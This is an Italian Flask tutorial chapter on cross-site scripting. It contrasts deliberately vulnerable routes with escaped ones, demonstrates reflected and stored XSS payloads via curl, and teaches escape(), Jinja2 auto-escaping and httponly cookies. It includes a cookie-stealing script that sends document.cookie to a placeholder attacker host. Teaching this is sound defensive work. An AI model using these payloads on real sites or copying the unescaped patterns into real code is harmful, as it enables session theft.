# Cross-Site Scripting (XSS)

Il `Cross-Site Scripting (XSS)` è una vulnerabilità di sicurezza che permette a un attaccante di inserire codice JavaScript malevolo all'interno di una pagina HTML generata dall'applicazione, facendolo eseguire direttamente nel browser della vittima.

Nel capitolo precedente abbiamo visto come leggere i dati inviati dall'utente (`request.args`, `request.form`) e come restituire HTML dalla nostra view. Abbiamo anche accennato al fatto che concatenare stringhe Python dentro tag HTML senza controlli espone l'applicazione a rischi di sicurezza.

Ora vediamo nel dettaglio come funziona questo attacco `XSS` su Flask e come prevenirlo.

Costruiamo una piccola app Flask di esempio con una route vulnerabile e una sicura:

```python
from flask import Flask, request
from markupsafe import escape

app = Flask(__name__)


@app.route("/saluta-vulnerabile")
def saluta_vulnerabile():
    """VULNERABILE: inserisce l'input utente direttamente nell'HTML con una f-string."""
    nome = request.args.get("nome", "Ospite")
    html = f"<h1>Ciao, {nome}!</h1>"
    print("HTML GENERATO:", html)  # guardiamo la stringa che riceve davvero il browser
    return html


@app.route("/saluta-sicura")
def saluta_sicura():
    """SICURA: effettua l'escape dei caratteri speciali HTML."""
    nome = request.args.get("nome", "Ospite")
    return f"<h1>Ciao, {escape(nome)}!</h1>"
```

### Caso 1 — input normale

```bash
curl "http://127.0.0.1:5000/saluta-vulnerabile?nome=Mario"
```

```html
<h1>Ciao, Mario!</h1>
```

Il browser riceve `<h1>Ciao, Mario!</h1>` e mostra il titolo normalmente.

### Caso 2 — input non valido (o inatteso)

Supponiamo che l'utente inserisca del testo che contiene simboli usati dall'HTML, come `<` o `>` (ad esempio `a < b > c` oppure un tag innocuo come `<b>Mario</b>`).

```bash
curl "http://127.0.0.1:5000/saluta-vulnerabile?nome=<b>Mario</b>"
```

```html
<h1>Ciao, <b>Mario</b>!</h1>
```

Il browser non sa distinguere tra l'HTML scritto da te (`<h1>`) e quello arrivato dall'utente (`<b>`): li interpreta entrambi come markup e renderizza "Mario" in grassetto, rompendo la struttura prevista della pagina.

### Caso 3 — input malevolo

```bash
curl "http://127.0.0.1:5000/saluta-vulnerabile?nome=<script>alert('XSS')</script>"
```

```html
<h1>Ciao, <script>alert('XSS')</script>!</h1>
```

Quando il browser apre questo URL, interpreta `<script>alert('XSS')</script>` come codice JavaScript legittimo del sito ed esegue l'alert. Un attaccante reale non userà `alert()`, ma codice per rubare dati, modificare la pagina o compiere azioni a nome dell'utente.

<details>
<summary>E se un filtro bloccasse il tag <code>&lt;script&gt;</code>? (es. <code>&lt;img src=x onerror=...&gt;</code>)</summary>

Molti principianti provano a difendersi rimuovendo manualmente la parola `<script>` con `.replace("<script>", "")`. **Non basta**: in HTML esistono decine di altri modi per eseguire JavaScript senza usare `<script>`.

Ad esempio:
```html
<img src="x" onerror="alert('XSS')">
```
Il browser prova a caricare l'immagine `"x"`, fallisce subito e scatena l'evento `onerror`, eseguendo comunque il codice JavaScript.

Non puoi contare su una blacklist scritta a mano: serve l'**escape** sistematico di tutti i caratteri speciali HTML.

</details>

---

Vediamo gli stessi casi usando `escape()` (fornita da `markupsafe`, già installata con Flask):

```bash
curl "http://127.0.0.1:5000/saluta-sicura?nome=<script>alert('XSS')</script>"
```

```html
<h1>Ciao, &lt;script&gt;alert(&#39;XSS&#39;)&lt;/script&gt;!</h1>
```

> **Pericolo**: con `f"<h1>{nome}</h1>"`, concatenazione (`+`) o `.format()` stai mescolando *codice HTML* e *dati utente* nella stessa stringa. Il browser non può distinguerli ed esegue tutto ciò che sembra un tag o uno script.

> **Regola pratica**: `escape()` trasforma `<`, `>`, `&`, `'` e `"` nelle rispettive entità HTML (`&lt;`, `&gt;`, ecc.). Il browser le **mostra come testo** sullo schermo invece di eseguirle. Nel **Capitolo 6** vedremo che i template **Jinja2** applicano questo escape **automaticamente** su tutte le variabili `{{ ... }}`.

---

## Tipologie principali di XSS

### 1. Reflected XSS (XSS riflesso)

È il caso visto sopra: il codice malevolo viaggia **nella richiesta HTTP** (di solito nella query string `request.args`) e viene subito "riflesso" nella risposta HTML dal server.

Per colpire una vittima, l'attaccante le invia un link truccato (via email, chat o social):

```text
http://127.0.0.1:5000/saluta-vulnerabile?nome=<script>alert('XSS')</script>
```

Appena la vittima clicca sul link, il suo browser esegue lo script nel contesto del sito legittimo.

### 2. Stored XSS (XSS persistente)

È ancora più pericoloso perché il payload malevolo **viene salvato sul server** (in una lista, un file o un database) e poi mostrato a tutti gli utenti che visitano la pagina.

Immaginiamo la nostra Todo List dove i task vengono salvati in memoria tramite `request.form`:

```python
from flask import Flask, request, redirect

app = Flask(__name__)

# Simuliamo un database in memoria con la lista dei task
tasks = ["Studiare Flask", "Fare la spesa"]


@app.route("/tasks", methods=["GET", "POST"])
def lista_tasks():
    if request.method == "POST":
        titolo = request.form.get("titolo", "")
        if titolo:
            tasks.append(titolo)
        return redirect("/tasks")

    # VULNERABILE: ogni task salvato viene concatenato direttamente nell'HTML
    html = "<h1>I miei task</h1><ul>"
    for t in tasks:
        html += f"<li>{t}</li>"
    html += "</ul>"
    return html
```

#### Simuliamo un attacco

Un utente malevolo invia questo task tramite il form (o con `curl`):

```bash
curl -X POST -d "titolo=<script>alert('Task infetto!')</script>" http://127.0.0.1:5000/tasks
```

Da questo momento in poi, **chiunque** visiti `GET /tasks` riceverà la pagina con il `<script>` dentro l'elenco `<ul>` e lo eseguirà automaticamente, senza bisogno di cliccare su alcun link strano.

---

## XSS e furto di cookie

Nel Capitolo 5 abbiamo visto come impostare un cookie con `resp.set_cookie("utente", "Mario")`. Se un sito è vulnerabile a XSS, uno script iniettato può leggere i cookie del browser tramite `document.cookie` e inviarli a un server esterno controllato dall'attaccante:

```html
<script>
  fetch("https://sito-attaccante.example/ruba?c=" + encodeURIComponent(document.cookie));
</script>
```

Se quel cookie contiene un identificativo di sessione, l'attaccante può impersonare la vittima senza conoscere la sua password.

### Come proteggersi su due livelli

1. **Prevenire l'XSS alla radice**: fare sempre l'escape dell'output (`escape(...)` o template Jinja2 con auto-escaping attivo).
2. **Proteggere i cookie sensibili con `httponly=True`**: impedisce a JavaScript (`document.cookie`) di leggere il cookie, anche in presenza di un XSS.

```python
resp = make_response("<h1>Login effettuato</h1>")
# httponly=True: il browser invia il cookie nelle richieste HTTP, ma lo nasconde a JavaScript
resp.set_cookie("sessione", "token_segreto", httponly=True)
```
